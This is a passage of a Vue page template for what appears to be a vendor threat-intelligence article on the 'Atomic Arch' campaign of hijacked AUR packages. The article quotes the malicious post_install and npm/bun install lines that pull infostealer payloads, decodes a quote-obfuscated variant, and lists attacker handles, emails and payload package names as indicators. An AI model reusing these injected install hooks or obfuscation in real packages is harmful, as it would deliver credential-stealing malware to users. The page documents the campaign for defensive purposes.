                            <span class="stat-tile__loading" />
                            <span class="mk-item-desc">&nbsp;</span>
                        </div>
                    </template>
                    <template v-else>
                        <div
                            v-for="s in heroStats"
                            :key="s.label"
                            class="mk-card stat-tile"
                        >
                            <span class="mk-stat">{{ fmt(s.value) }}</span>
                            <span class="mk-item-desc">{{ s.label }}</span>
                        </div>
                    </template>
                </div>
            </div>
            <div class="mk-wrap mk-wrap--prose">
                <div class="mk-prose">
                    <aside class="update-note">
                        <div class="update-note__date">
                            <VIcon
                                icon="mdi-update"
                                size="16"
                            />
                            Updated 16 June 2026
                        </div>
                        <p class="update-note__body">
                            The campaign is now tracked as a single consolidated VDB record (first observed
                            <strong>11 June 2026</strong>). Our dataset holds <strong>1,903</strong> malicious AUR
                            records across <strong>357</strong> linked attacker accounts. The most prolific impostor
                            maintainers (<code>adelaidacervera</code> at 72, <code>annikkitikkanen</code> at 64 and
                            <code>charlottedurand</code> at 61) are each linked to dozens of hijacked packages; the
                            long tail of accounts carries ~16 apiece. The npm payload arm is attributed to the
                            operator behind <code>atomic-lockfile@1.4.2</code> (publisher <code>herbsobering</code>,
                            GHCR image owner <code>fardewoak</code>). Every figure below updates live from the VDB
                            feed, so treat each as a lower bound on a moving target.
                        </p>
                    </aside>
                    <div class="section-eyebrow">
                        What actually happened
                    </div>
                    <h2 class="section-title">
                        A trust model, used exactly as designed, against its users.
                    </h2>
                    <p class="prose">
                        The AUR is not a curated repository and never claimed to be. It is a collection of
                        user-submitted build recipes; the social contract is that you read the PKGBUILD before you
                        build it. Atomic Arch is what happens when an attacker collects maintainer credentials,
                        adopts orphaned packages, and bets, correctly, that almost nobody runs
                        <code class="inline-code">less PKGBUILD</code> first.
                    </p>
                    <p class="prose">
                        On the malicious revisions the <strong>Maintainer</strong> field and contributor lines were
                        overwritten and a build-time fetch was injected, in two parallel waves. The npm wave ran
                        <code class="inline-code">npm install atomic-lockfile minimist chalk</code>
                        (<code class="inline-code">minimist</code> and <code class="inline-code">chalk</code> are
                        legitimate decoys; <code class="inline-code">atomic-lockfile</code> is the payload); a Bun
                        wave ran <code class="inline-code">bun install js-digest</code>.
                        <code class="inline-code">makepkg</code> dutifully ran it, dropping a bundled Linux binary:
                        a <strong>Rust infostealer</strong> (GitHub/npm credentials, SSH keys, Vault tokens, browser
                        cookies, Slack/Discord/Teams/Telegram) paired with an <strong>eBPF rootkit</strong> that
                        hides PIDs and sockets and kills <code class="inline-code">ptrace</code>, beaconing to a Tor
                        <code class="inline-code">.onion</code> C2.
                    </p>
                    <p class="prose">
                        Scale climbed as people dug in: first ~400, then "7 to 900", then
                        <strong>~1,579</strong> at last public count (about 1.4% of the AUR's ~100k packages), with
                        more still arriving. As of <strong>16 June 2026</strong> our own dataset holds
                        <strong>1,903</strong> malicious AUR records and <strong>357</strong> attacker accounts (each
                        malicious package tended to use a fresh AUR account). Treat any single number, ours included,
                        as a lower bound on a moving target.
                    </p>
                    <p class="prose">
                        The same hijack vector also drew copycats with a very different intent. On
                        <strong>14 June 2026</strong> a second wave, call it the
                        <strong>"Albanian virus"</strong> wave, took over packages like
                        <code class="inline-code">rakudo-star</code> (impostor maintainer
                        <code class="inline-code">pingwin840</code>, replacing the legitimate submitter
                        <code class="inline-code">maleadt</code>) and injected not a stealer but a
                        <code class="inline-code">post_install()</code> that appends a Russian-language taunt to every
                        shell rc file (<code class="inline-code">/etc/bash.bashrc</code>,
                        <code class="inline-code">/etc/zsh/zshrc</code>,
                        <code class="inline-code">/etc/fish/config.fish</code>) via a dropped
                        <code class="inline-code">/etc/profile.d/albanianvirus2.sh</code>. It is
                        <strong>protestware, not malware</strong>; the author brags they "didn't even add real
                        viruses", and self-credits the handles <code class="inline-code">stoppampers</code>,
                        <code class="inline-code">rclxit</code> and <code class="inline-code">mr sugoma</code>. We
                        track it as its own wave precisely because the line matters: a benign-but-hostile takeover
                        (e.g. <code class="inline-code">gtk2+extra</code>, same payload) still proves the maintainer
                        controls arbitrary root-time code execution on every machine that builds it, and the next
                        actor to adopt that orphan may not be so theatrical.
                    </p>

                    <div class="chain">
                        <div
                            v-for="s in chain"
                            :key="s.n"
                            class="chain-step"
                        >
                            <div class="chain-n">
                                {{ s.n }}
                            </div>
                            <div>
                                <div class="chain-t">
                                    {{ s.t }}
                                </div>
                                <div class="chain-d">
                                    {{ s.d }}
                                </div>
                            </div>
                        </div>
                    </div>

                    <div class="deobf">
                        <div class="deobf-label">
                            The plain variant: inadyn-mt
                        </div>
                        <code class="deobf-raw">-# Maintainer: Marcin Wieczorek &lt;marcin@marcin.co&gt;  →  +&lt;vyindpettersen@gmail.com&gt;
                            +depends=('bun')   +install=inadyn-mt-deps.install</code>
                        <code class="deobf-dec">post_install() { cd /tmp &amp;&amp; bun add yargs dotenv ansi-colors js-digest }</code>
                        <p class="deobf-note">
                            The un-hidden form: maintainer email swapped, <code class="inline-code">bun</code> added,
                            a <code class="inline-code">-deps.install</code> hook dropped. yargs, dotenv and
                            <code class="inline-code">ansi-colors</code> are legitimate decoys;
                            <code class="inline-code">js-digest</code> is the payload.
                        </p>
                        <div
                            class="deobf-label"
                            style="margin-top:16px"
                        >
                            The obfuscated variant: htbrowser-bin, de-quoted
                        </div>
                        <code class="deobf-raw">post_install →  b"u"n  'a'"d"'d'  $'\x63'd  …ansi-colors…  nextfile-js</code>
                        <div class="deobf-arrow">
                            decodes to
                        </div>
                        <code class="deobf-dec">cd /tmp &amp;&amp; bun add ansi-colors nextfile-js</code>
                        <p class="deobf-note">
                            Every token is split with quotes and ANSI-C hex escapes so the literal strings never
                            appear; <code class="inline-code">ansi-colors</code> is a real, popular package used as
                            camouflage and <code class="inline-code">nextfile-js</code> is the suspicious arg. It
                            beats <code class="inline-code">git log -S "bun"</code>, not a shell-aware resolver, and
                            it is crude enough that the second wave was first spotted by a community member running
                            a local LLM over the diffs.
                            Verify: <a
                                href="https://aur.archlinux.org/cgit/aur.git/commit/?h=htbrowser-bin"
                                target="_blank"
                                rel="noopener noreferrer"
                            >htbrowser-bin commit ↗</a>
                        </p>
                    </div>

                    <div
                        class="block-label"
                        style="margin-top:24px"
                    >
                        <VIcon
                            size="18"
                            style="margin-right:4px"
                        >
                            mdi-package-variant-closed-remove
                        </VIcon>
                        Affected AUR packages
                        <span class="block-note">sample across the npm and bun waves (the full list lives on the aur-general thread); each verifiable in cgit</span>
                    </div>
                    <div class="ioc-values affected-list">
                        <code
                            v-for="p in affectedPackages"
                            :key="p"
                            class="ioc-chip"
                        >{{ p }}</code>
                    </div>
                    <p
                        class="prose prose--muted"
                        style="margin-top:14px"
                    >
                        And the vector is already being copied: a separate upload of
                        <code class="inline-code">google-chrome-stable</code> skipped the bun hook entirely and
                        simply pointed its source at <code class="inline-code">segs.lol</code>, a meme file-host,
                        instead of Google. Same idea, blunter delivery; the genie is out of the bottle.
                    </p>
                </div>
            </div>
        </section>

        <!-- Live evidence: the two arms -->
        <section
            ref="evidenceRef"
            class="mk-section reveal-band"
            data-band="cream"
            :class="{ 'animate-in': evidenceVisible }"
        >
            <div class="mk-wrap">
                <div class="mk-head">
                    <span class="mk-ey">
                        The evidence (sampled from the VDB)
                    </span>
                    <h2 class="mk-h2 mk-h2--narrow">
                        Two arms: the AUR hijack and its npm payload
                    </h2>
                </div>

                <figure
                    v-if="iocEntries.length"
                    class="chart-card"
                >
                    <figcaption class="chart-title">
                        Indicator samples by type <span class="chart-sub">across both arms</span>
                    </figcaption>
                    <VueApexCharts
                        v-if="!loading"
                        type="donut"
                        height="320"
                        :options="iocDonutOptions"
                        :series="iocDonutSeries"
                    />
                </figure>

                <p
                    v-if="payloadDegraded"
                    class="prose prose--muted text-center"
                >
                    Live campaign data is briefly unavailable. The technical sections below stand on their own; the
                    sampled tables will populate when the feed refreshes.
                </p>

                <template
                    v-for="c in orderedArms"
                    :key="c.key"
                >
                    <article
                        class="campaign-card"
                        :class="{ 'campaign-card--headline': c.headline }"
                    >
                        <div class="campaign-head">
                            <div>
                                <div class="campaign-name">
                                    {{ c.name }}
                                </div>
                                <div class="campaign-meta">
                                    <span class="mk-pill">{{ c.ecosystem === 'aur' ? 'Arch (AUR)' : c.ecosystem }}</span>
                                    <span class="campaign-date">First disclosed {{ c.startDate }}</span>
                                </div>
                            </div>
                            <div class="campaign-counts">
                                <div class="count-pill">
                                    <span class="count-n">{{ fmt(c.actorCount) }}</span><span class="count-l">actors</span>
                                </div>
                                <div class="count-pill">
                                    <span class="count-n">{{ fmt(c.cveCount) }}</span><span class="count-l">records</span>
                                </div>
                                <div class="count-pill">
                                    <span class="count-n">{{ fmt(c.packageCount) }}</span><span class="count-l">pkg IOCs</span>
                                </div>
                                <div class="count-pill">
                                    <span class="count-n">{{ fmt(c.iocCount) }}</span><span class="count-l">indicators</span>
                                </div>
                            </div>
                        </div>

                        <p class="campaign-desc">
                            {{ c.description }}
                        </p>

                        <div class="block-label">
                            <VIcon
                                size="18"
                                style="margin-right:4px"
                            >
                                mdi-account-alert-outline
                            </VIcon>
                            Attacker accounts
                            <span
                                v-if="c.actorsShown < c.actorCount"
                                class="block-note"
                            >sample, showing {{ c.actorsShown }} of {{ fmt(c.actorCount) }}</span>
                        </div>
                        <div
                            v-if="c.actors.length"
                            class="actor-table-wrap"
                        >
                            <table class="actor-table">
                                <thead>
                                    <tr>
                                        <th>Platform</th><th>Account</th><th>Email</th><th>Role</th><th class="ta-r">
                                            Threats
                                        </th>
                                    </tr>
                                </thead>
                                <tbody>
                                    <tr
                                        v-for="a in c.actors"
                                        :key="a.platform + a.identifier"
                                    >
                                        <td>
                                            <span class="mk-pill">{{ a.platform }}</span>
                                        </td>
                                        <td class="mono">
                                            <a
                                                v-if="a.profileUrl"
                                                :href="a.profileUrl"
                                                target="_blank"
                                                rel="noopener noreferrer"
                                            >{{ a.identifier }}</a>
                                            <span v-else>{{ a.identifier }}</span>
                                        </td>
                                        <td class="mono email-cell">
                                            {{ a.email || a.keyEmails || 'N/A' }}
                                        </td>
                                        <td>{{ a.actorType }}</td>
                                        <td class="ta-r mono">
                                            {{ a.threatCount }}
                                        </td>
                                    </tr>
                                </tbody>
                            </table>
                        </div>
                        <p
                            v-else
                            class="prose prose--muted"
                        >
                            Group-attributed in the live feed, the named operators for this arm are covered in the
                            attribution deep-dives below.
                        </p>

                        <div
                            v-if="campaignEmails(c).length"
                            class="email-callout"
                        >
                            <VIcon
                                size="16"
                                style="margin-right:4px"
                            >
                                mdi-email-alert-outline
                            </VIcon>
                            Recovered emails (attacker-supplied): <span class="mono">{{ campaignEmails(c).join(', ') }}</span>
                        </div>

                        <div class="block-label mt-6">
                            <VIcon
                                size="18"
                                style="margin-right:4px"
                            >
                                mdi-fingerprint
                            </VIcon>
                            Indicator samples
                        </div>
                        <div
                            v-if="c.iocs.length"
                            class="ioc-groups"
                        >
                            <div
                                v-for="g in c.iocs"
                                :key="g.iocType"
                                class="ioc-group"
                            >
                                <div class="ioc-group-head">
                                    {{ iocLabel(g.iocType) }}
                                    <span class="ioc-count">{{ g.total }}<span v-if="g.truncated"> · sample {{ g.values.length }}</span></span>
                                </div>
                                <div class="ioc-values">
                                    <code
                                        v-for="v in g.values"
                                        :key="v"
                                        class="ioc-chip"
                                    >{{ v }}</code>
                                </div>
                            </div>
                        </div>
                        <p
                            v-else
                            class="prose prose--muted"
                        >
                            No indicator sample loaded for this arm yet.
                        </p>
                    </article>
                </template>

                <div class="mk-actions mk-actions--center">
                    <button
                        type="button"
                        class="mk-btn mk-btn--ink"
                        :disabled="!campaigns.length"
                        @click="downloadCsv"
                    >
                        <VIcon
                            icon="mdi-download"
                            size="18"
                        />
                        Download the IOC sample (CSV)
                    </button>
                </div>
            </div>
        </section>

        <!-- Reconstructed investigation -->
        <section
            ref="investRef"
            class="mk-section reveal-band"
            data-band="cream"
            :class="{ 'animate-in': investVisible }"
        >
            <div class="mk-wrap mk-wrap--prose">
                <div class="mk-prose">
                    <span class="mk-ey">
                        Reconstruction
                    </span>
                    <h2 class="section-title">
                        How we found the IOCs
                    </h2>
                    <p class="prose">
                        The findings above are tidy because hindsight is tidy. The work that produces them is not.
                        Below is the same campaign reassembled into the path a patient analyst walks to reach it,
                        loose thread first, with the dead ends, decoys and false flags left in.
                    </p>

                    <div class="invest">
                        <div
                            v-for="(b, i) in investigation"
                            :key="i"
                            class="invest-item"
                            :class="b.kind === 'aside' ? 'invest-aside' : 'invest-beat'"
                        >
                            <div class="invest-head">
                                <span
                                    v-if="b.n"
                                    class="invest-n"
                                >{{ b.n }}</span>
                                <span
                                    v-else-if="b.tag"
                                    class="invest-tag"
                                >{{ b.tag }}</span>
                                <h3 class="invest-title">
                                    {{ b.title }}
                                </h3>
                            </div>
                            <p class="invest-body">
                                {{ b.body }}
                            </p>
                        </div>
                    </div>
                </div>
            </div>
        </section>

        <!-- Technique deep-dives -->
        <section
            ref="techRef"
            class="mk-section reveal-band"
            data-band="cream"
            :class="{ 'animate-in': techVisible }"
        >
            <div class="mk-wrap">
                <div class="mk-head">
                    <span class="mk-ey">
                        Deep dives
                    </span>
                    <h2 class="mk-h2 mk-h2--narrow">
                        Every technique, on its own terms
                    </h2>
                    <p class="mk-lede">
                        Each card is one technique the processor applies: what it does, what it surfaced for Atomic Arch,
                        and where it is thin. Samples are VDB / cited-source values.
                    </p>
                </div>

                <div class="phase-label">
                    Detection: is this package malicious?
                </div>
                <div class="tech-grid">
                    <article
                        v-for="t in detectionTechniques"
                        :key="t.id"
                        class="tech-card"
                    >
                        <div class="tech-head">
                            <span class="mk-pill">Detection</span><span class="tech-title">{{ t.title }}</span>
                        </div>
                        <p class="tech-mech">
                            {{ t.mechanism }}
                        </p>
                        <div class="tech-caught">
                            <span class="tech-tag">What it caught</span>{{ t.caught }}
                        </div>
                        <div
                            v-if="t.samples?.length"
                            class="tech-samples"
                        >
                            <span class="tech-tag">Samples</span>
                            <code
                                v-for="s in t.samples"
                                :key="s"
                                class="ioc-chip"
                            >{{ s }}</code>
                        </div>
                        <div
                            v-if="t.limitation"
                            class="tech-limit"
                        >
                            <VIcon
                                size="14"
                                style="margin-right:4px"
                            >
                                mdi-alert-outline
                            </VIcon>{{ t.limitation }}
                        </div>
                        <a
                            v-if="t.source"
                            class="tech-src"
                            :href="t.source.url"
                            target="_blank"
                            rel="noopener noreferrer"
                        >{{ t.source.label }} ↗</a>
                    </article>
                </div>

                <div class="phase-label mt-10">
                    Attribution: who shipped it?
                </div>
                <div class="tech-grid">
                    <article
                        v-for="t in attributionTechniques"
                        :key="t.id"
                        class="tech-card"
                    >
                        <div class="tech-head">
                            <span class="mk-pill">Attribution</span><span class="tech-title">{{ t.title }}</span>
                        </div>
                        <p class="tech-mech">
                            {{ t.mechanism }}
                        </p>
                        <div class="tech-caught">
                            <span class="tech-tag">What it caught</span>{{ t.caught }}
                        </div>
                        <div
                            v-if="t.samples?.length"
                            class="tech-samples"
                        >
                            <span class="tech-tag">Samples</span>
                            <code
                                v-for="s in t.samples"
                                :key="s"
                                class="ioc-chip"
                            >{{ s }}</code>
                        </div>
                        <div
                            v-if="t.limitation"
                            class="tech-limit"
                        >
                            <VIcon
                                size="14"
                                style="margin-right:4px"
                            >
                                mdi-alert-outline
                            </VIcon>{{ t.limitation }}
                        </div>
                        <a
                            v-if="t.source"
                            class="tech-src"
                            :href="t.source.url"
                            target="_blank"
                            rel="noopener noreferrer"
                        >{{ t.source.label }} ↗</a>
                    </article>
                </div>

                <div class="phase-label mt-10">
                    Indicators: what does it leave behind?
                </div>
                <div class="tech-grid">
                    <article
                        v-for="t in indicatorTechniques"
                        :key="t.id"
                        class="tech-card"
                    >
                        <div class="tech-head">
                            <span class="mk-pill">Indicators</span><span class="tech-title">{{ t.title }}</span>
                        </div>
                        <p class="tech-mech">
                            {{ t.mechanism }}
                        </p>
                        <div class="tech-caught">
                            <span class="tech-tag">What it caught</span>{{ t.caught }}
                        </div>
                        <div
                            v-if="t.samples?.length"
                            class="tech-samples"
                        >
                            <span class="tech-tag">Samples</span>
                            <code
                                v-for="s in t.samples"
                                :key="s"
                                class="ioc-chip"
                            >{{ s }}</code>
                        </div>
                        <a
                            v-if="t.source"
                            class="tech-src"
                            :href="t.source.url"
                            target="_blank"
                            rel="noopener noreferrer"
                        >{{ t.source.label }} ↗</a>
                    </article>
                </div>
            </div>
        </section>

        <!-- Limitations: the page's one sand pull-out -->
        <section
            ref="limitRef"
            class="mk-section mk-section--sand reveal-band"
            data-band="sand"
            :class="{ 'animate-in': limitVisible }"
        >
            <div class="mk-wrap mk-wrap--prose">
                <div class="mk-prose">
                    <div class="section-eyebrow">
                        What this is not
                    </div>
                    <h2 class="section-title">
                        Where to be skeptical, including of us
                    </h2>
                    <ul class="limit-list">
                        <li><strong>An identity is not a person.</strong> The recovered emails and handles are what an attacker typed into a hijacked field or a throwaway publisher account. We attribute the account; we make no claim about the human behind it.</li>
                        <li><strong>Static analysis has a ceiling.</strong> The engine reads PKGBUILD and Ruby text; it does not execute anything in a sandbox. It will miss payloads that only assemble at runtime, and it has produced false positives (we demoted plain-http sources after one). Treat a verdict as a strong lead, not a court ruling.</li>
                        <li><strong>Some of this is borrowed.</strong> The malware analysis (the deps/dependencies ELF, the eBPF rootkit, the C2) is the work of independent researcher Wanos (ioctl.fail) and FININ's Michael Tagert via Bleeping Computer; the hashes, the .onion and the PLYSHKA handle come from community IOC lists. We ingest, deduplicate and cite them; we did not first-source them.</li>
                        <li><strong>Reconstruction, not prophecy.</strong> The AUR side is a backfill of a disclosed incident. It is valuable for hunting and correlation; it was not an early warning, and we will not pretend it was.</li>
                        <li><strong>The payload-package list is contested, and partly hidden.</strong> Public write-ups don't agree on a complete set, and the obfuscated wave deliberately splits names so they never appear as searchable strings. We track the corroborated payloads (atomic-lockfile, js-digest, lockfile-js, and the de-quoted nextfile-js); ansi-colors, minimist and chalk are legitimate decoys, not malware. A name we can only see after de-quoting belongs in the data first, with its commit, not asserted in prose.</li>
                        <li><strong>Samples, not the full set.</strong> Indicator lists are capped per type for display; the true totals sit beside each group. If you need the complete set, take the CSV.</li>
                    </ul>
                </div>
            </div>
        </section>

        <!-- In defense of the AUR -->
        <section
            ref="defenseRef"
            class="mk-section reveal-band"
            data-band="cream"
            :class="{ 'animate-in': defenseVisible }"
        >
            <div class="mk-wrap mk-wrap--prose">
                <div class="mk-prose">
                    <div class="section-eyebrow">
                        In fairness
                    </div>
                    <h2 class="section-title">
                        This was not an AUR vulnerability
                    </h2>
                    <p class="prose">
                        Nothing in <code class="inline-code">pacman</code> or <code class="inline-code">makepkg</code>
                        was exploited. No parser was overflowed, no signature was forged. The attackers logged into
                        accounts that did not belong to them and edited build scripts that, by design, run on your
                        machine with your blessing. That is a credential-hygiene failure and a layer-8 trust
                        decision, not a flaw in the repository.
                    </p>
                    <p class="prose">
                        And mind the blast radius: the official, signed Arch repositories were <strong>not</strong>
                        touched. They are maintained separately and are far harder to compromise. This was the
                        <strong>AUR</strong>, the unreviewed, user-submitted repository that Arch explicitly tells
                        you to read before you build.
                    </p>
                    <p class="prose">
                        The soft spot is structural: roughly <strong>15,000 orphaned packages</strong> sit
                        unmaintained, and adopting one is auto-accepted with no controls; an account seconds old can
                        take over a trusted name and push a build script. That, not any exploit, is the whole attack.
                        The blast radius stayed small (atomic-lockfile drew a few hundred installs before npm placed
                        a security hold on it) precisely because orphaned packages are mostly unused, but a popular
                        package left to go orphan would change that arithmetic entirely. The fix the threads keep
                        converging on is account-age / adoption gating and review before publish. The controls that
                        already work bracket the problem: Chaotic-AUR was untouched because it has no orphans and
                        reviews every build before it ships, and SteamOS, also Arch-based, ships with the AUR off
                        by default and was never exposed. Continuous, automated review of the feed is exactly the
                        gap on the AUR itself.
                    </p>
                    <p class="prose">
                        And this is not the first time: a separate, smaller 2025 incident saw three fake browser
                        packages (<code class="inline-code">firefox-patch-bin</code>,
                        <code class="inline-code">librewolf-fix-bin</code>,
                        <code class="inline-code">zen-browser-patched-bin</code>) from the handle
                        <code class="inline-code">dlagents</code> ship a CHAOS RAT that installed a systemd service
                        opening an encrypted reverse shell on 443. Different malware, same root cause; Arch pulled
                        them within 48 hours. Atomic Arch is that lesson at scale, which is why "it'll happen again"
                        is a prediction, not a worry.
                    </p>
                    <p class="prose">
                        The AUR did the unglamorous things right: the malicious revisions are public and diffable in
                        cgit, the disclosure went out on a public mailing list, and the bad packages were pulled
                        quickly. Reproducible builds are wonderful, but they cannot save you from a reproducible
                        mistake, and "curl | bash" was a supply-chain attack long before anyone gave it a logo.
                        The AUR is exactly as safe as the habit of reading the recipe; the wiki has said so for
                        twenty years. (Yes, I use Arch btw, which is precisely why this one stings.)
                    </p>
                    <div class="source-box">
                        <div class="source-box-title">
                            Verify everything here
                        </div>
                        <ul class="source-list">
                            <li
                                v-for="s in sources"
                                :key="s.url"
                            >
                                <a
                                    :href="s.url"
                                    target="_blank"
                                    rel="noopener noreferrer"
                                >{{ s.label }} ↗</a>
                            </li>
                        </ul>
                    </div>
                </div>
            </div>
        </section>

        <!-- CTA (the only marketing on the page) -->
        <MkCta
            eyebrow="Vulnesis Package Firewall"
            location="article_atomic_arch"
            :lede="`The Vulnesis Package Firewall checks each install against this same malware intelligence, across ${PACKAGE_FIREWALL_REGISTRY_COUNT} registries, before the dependency reaches your build. The next Atomic Arch should fail at the gate, not in the postmortem.`"
        >
            <template #title>
                Every account above was caught <em>after</em> it shipped.
            </template>
            <template #actions>
                <RouterLink
                    to="/features/package-firewall"
                    class="mk-btn mk-btn--sand"
                    @click="trackFirewallCta"
                >
                    Block these before they install →
                </RouterLink>
                <RouterLink
                    to="/articles/malware-intelligence"
                    class="mk-btn mk-btn--ghost"
                >
                    Browse every tracked campaign &amp; actor →
                </RouterLink>
                <a
                    href="https://docs.vulnes.is/vdb-api/sources/overview/"
                    class="mk-btn mk-btn--ghost"
                    target="_blank"
                    rel="noopener noreferrer"
                >
                    All {{ VDB_SOURCES }} sources
                </a>
            </template>
        </MkCta>
    </SeoPageLayout>
</template>

<style lang="scss" scoped>
@use "@styles/marketing" as mk;

@include mk.section;
@include mk.wrap;
@include mk.type;
@include mk.buttons;
@include mk.card;
@include mk.pill;
@include mk.layout;
@include mk.prose;

// Bands fade up once as they scroll in; everything shows at once under reduced motion.
.reveal-band {
    opacity: 0;
    transform: translateY(30px);
    transition: opacity 0.7s ease, transform 0.7s ease;

    &.animate-in {
        opacity: 1;
        transform: none;
    }

    @media (prefers-reduced-motion: reduce) {
        opacity: 1;
        transform: none;
        transition: none;
    }
}

.mk-hero__lede strong {
    color: var(--vx-mint);
    font-weight: 600;
}

// ── Figures from the feed, as white cards above the prose ───────────────────
.stat-tiles { margin-bottom: 56px; }

.stat-tile {
    .mk-stat { color: mk.$mint-on-light; }
    .mk-item-desc { margin-top: 10px; }
}

.stat-tile__loading {
    display: block;
    width: 96px;
    height: 40px;
    border-radius: 6px;
    background: mk.ink(8%);
    animation: pulse 1.5s infinite;

    @media (prefers-reduced-motion: reduce) { animation: none; }
}

@keyframes pulse {
    0%, 100% { opacity: 0.4; }
    50% { opacity: 0.8; }
}

// ── Prose ───────────────────────────────────────────────────────────────────
.section-eyebrow {
    font-family: mk.$mono;
    font-size: 12px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: mk.$mint-on-light;
}

.mk-prose .section-title {
    margin-top: 14px;
    text-wrap: balance;
}

.mk-prose > .mk-ey + .section-title,
.mk-prose > .section-eyebrow + .section-title { margin-top: 14px; }

.prose {
    color: var(--vx-fg-muted);

    &--muted { font-style: italic; }
}

.inline-code,
.update-note__body code,
.invest-body code {
    font-family: mk.$mono;
    font-size: 0.86em;
    padding: 1px 6px;
    border-radius: 6px;
    background: var(--vx-ink-05);
    color: var(--vx-ink);
}

// Dated update callout
.update-note {
    margin: 0 0 40px;
    padding: 18px 22px;
    border-radius: 14px;
    border: 1px solid mk.$hair-soft;
    background: var(--vx-white);
}

.update-note__date {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    font-family: mk.$mono;
    font-size: 12px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: mk.$mint-on-light;
    margin-bottom: 8px;
}

.update-note__body {
    margin: 0;
    font-size: 15px;
    line-height: 1.6;
    color: var(--vx-fg-muted);

    strong { color: var(--vx-ink); }
}

// Attack chain: numbered steps, the step text names each stage
.chain {
    margin: 28px 0 8px;
    display: flex;
    flex-direction: column;
    gap: 12px;
}

.chain-step {
    display: flex;
    gap: 14px;
    align-items: flex-start;
    padding: 16px 18px;
    border: 1px solid mk.$hair-soft;
    border-radius: 12px;
    background: var(--vx-white);

    .chain-n {
        flex: none;
        width: 28px;
        height: 28px;
        border-radius: 999px;
        background: var(--vx-ink);
        color: var(--vx-cream);
        font-family: mk.$mono;
        font-size: 13px;
        display: flex;
        align-items: center;
        justify-content: center;
    }

    .chain-t { font-weight: 600; font-size: 16px; color: var(--vx-ink); margin-bottom: 2px; }
    .chain-d { font-size: 15px; line-height: 1.6; color: var(--vx-fg-muted); }
}

// De-obfuscation callout
.deobf {
    margin-top: 24px;
    border: 1px solid mk.$hair-soft;
    border-radius: 12px;
    padding: 18px 20px;
    background: var(--vx-white);
}

.deobf-label {
    font-family: mk.$mono;
    font-size: 12px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: mk.$mint-on-light;
    margin-bottom: 10px;
}

.deobf-raw,
.deobf-dec {
    display: block;
    font-family: mk.$mono;
    font-size: 13px;
    line-height: 1.6;
    padding: 8px 10px;
    border-radius: 6px;
    word-break: break-all;
}

.deobf-raw { background: var(--vx-ink-05); color: var(--vx-fg-muted); }
.deobf-dec { background: var(--vx-ink-3); color: var(--vx-mint); }

.deobf-arrow {
    font-family: mk.$mono;
    font-size: 11px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: var(--vx-fg-muted);
    text-align: center;
    margin: 6px 0;
}

.deobf-note {
    font-size: 14px;
    line-height: 1.55;
    color: var(--vx-fg-muted);
    margin: 12px 0 0;
}

// ── Evidence ────────────────────────────────────────────────────────────────
.chart-card {
    max-width: 820px;
    margin: 0 auto 40px;
    border-radius: 14px;
    padding: 22px;
    border: 1px solid mk.$hair-soft;
    background: var(--vx-white);
}

.chart-title {
    font-weight: 600;
    font-size: 16px;
    color: var(--vx-ink);
    margin-bottom: 12px;

    .chart-sub { font-weight: 400; font-size: 14px; color: var(--vx-fg-muted); }
}

.campaign-card {
    border-radius: 16px;
    padding: 28px 28px 32px;
    margin-bottom: 24px;
    border: 1px solid mk.$hair-soft;
    background: var(--vx-white);

    &--headline { border-color: mk.$hair; box-shadow: var(--shadow-pop); }
}

.campaign-head {
    display: flex;
    justify-content: space-between;
    align-items: flex-start;
    gap: 18px;
    flex-wrap: wrap;
    margin-bottom: 12px;
}

.campaign-name {
    font-family: mk.$display;
    font-weight: 400;
    font-size: 34px;
    line-height: 1.1;
    color: var(--vx-ink);
}

.campaign-meta {
    display: flex;
    align-items: center;
    gap: 10px;
    margin-top: 10px;

    .campaign-date { font-size: 14px; color: var(--vx-fg-muted); }
}

.campaign-counts { display: flex; gap: 10px; flex-wrap: wrap; }

.count-pill {
    display: flex;
    flex-direction: column;
    align-items: center;
    min-width: 72px;
    padding: 8px 12px;
    border-radius: 12px;
    background: var(--vx-cream);
    border: 1px solid mk.$hair-soft;

    .count-n { font-family: mk.$display; font-size: 24px; line-height: 1.1; color: mk.$mint-on-light; }
    .count-l { font-family: mk.$mono; font-size: 11px; text-transform: uppercase; letter-spacing: 0.12em; color: var(--vx-fg-muted); }
}

.campaign-desc {
    font-size: 16px;
    line-height: 1.65;
    color: var(--vx-fg-muted);
    margin: 8px 0 20px;
    max-width: 80ch;
}

.block-label {
    display: flex;
    align-items: center;
    flex-wrap: wrap;
    font-family: mk.$mono;
    font-size: 12px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: var(--vx-ink);
    margin-bottom: 12px;

    .block-note {
        font-family: mk.$sans;
        text-transform: none;
        letter-spacing: 0;
        font-size: 13px;
        margin-left: 10px;
        color: var(--vx-fg-muted);
    }
}

.actor-table-wrap {
    max-height: 420px;
    overflow: auto;
    border: 1px solid mk.$hair-soft;
    border-radius: 10px;
}

.actor-table {
    width: 100%;
    border-collapse: collapse;
    font-size: 14px;

    th, td { text-align: left; padding: 8px 12px; border-bottom: 1px solid mk.$hair-soft; }

    th {
        position: sticky;
        top: 0;
        background: var(--vx-white);
        font-family: mk.$mono;
        font-size: 11px;
        font-weight: 400;
        text-transform: uppercase;
        letter-spacing: 0.12em;
        color: var(--vx-fg-muted);
    }

    .ta-r { text-align: right; }
    .email-cell { color: var(--vx-ink); }
    a { color: mk.$mint-on-light; text-decoration: none; }
}

.mono { font-family: mk.$mono; font-size: 13px; }

.email-callout {
    margin-top: 14px;
    padding: 10px 14px;
    border-radius: 10px;
    background: color-mix(in srgb, var(--vx-coral) 8%, transparent);
    border: 1px solid color-mix(in srgb, var(--vx-coral) 30%, transparent);
    font-size: 14px;
    color: var(--vx-ink);

    .mono { word-break: break-all; }
}

.ioc-groups {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(280px, 1fr));
    gap: 16px;
}

.ioc-group {
    border: 1px solid mk.$hair-soft;
    border-radius: 10px;
    padding: 12px 14px;
    background: var(--vx-cream);
}

.ioc-group-head {
    display: flex;
    justify-content: space-between;
    font-family: mk.$mono;
    font-size: 11px;
    letter-spacing: 0.12em;
    text-transform: uppercase;
    color: var(--vx-ink);
    margin-bottom: 8px;

    .ioc-count { color: mk.$mint-on-light; }
}

.ioc-values {
    display: flex;
    flex-wrap: wrap;
    gap: 6px;
    max-height: 220px;
    overflow: auto;
}

.ioc-chip {
    font-family: mk.$mono;
    font-size: 12px;
    padding: 3px 7px;
